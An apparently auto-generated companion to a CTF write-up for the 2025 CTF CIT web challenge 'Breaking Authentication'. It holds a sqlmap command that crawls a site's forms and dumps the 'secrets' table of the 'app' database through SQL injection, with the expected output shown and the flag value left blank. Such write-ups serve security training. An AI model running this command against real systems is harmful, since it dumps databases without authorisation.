# Breaking Authentication

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7AFFB5D3BAA4D13B`
> Repository: silly-lily/CTF-Writeups
> Original path: 2025_CTF_CIT/Web/Breaking_Authentication/README.md
> Source: https://github.com/silly-lily/CTF-Writeups/blob/052e8f003ca8db06134b81e7b776fc086280b930/2025_CTF_CIT/Web/Breaking_Authentication/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 2025 CTF CIT
**Difficulty:** 

## Description

The website is vulnerable to SQLi: We dump the secrets table using sqlmap and find the flag:

## Concept

Reproduce the documented solution for Breaking Authentication and recover the flag.

## Objective

Reproduce the documented solution for Breaking Authentication and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Flag

## Tools

sqlmap

## Phases

### flag_recovery: Flag

The website is vulnerable to SQLi: We dump the secrets table using sqlmap and find the flag:

```bash
sqlmap -u "http://{target_ip}:58001/" --no-logging --batch --forms --crawl=1 -D app -T secrets --dump
```

**Expected:** Database: app
Table: secrets
[1 entry]
+--------+-----------------------+
| name   | value                 |
+--------+-----------------------+
| flag   |  |
+--------+-----------------------+

## Source

- Repository: `silly-lily/CTF-Writeups`
- Path: `2025_CTF_CIT/Web/Breaking_Authentication/README.md`
- Commit: `052e8f003ca8db06134b81e7b776fc086280b930`
- URL: https://github.com/silly-lily/CTF-Writeups/blob/052e8f003ca8db06134b81e7b776fc086280b930/2025_CTF_CIT/Web/Breaking_Authentication/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
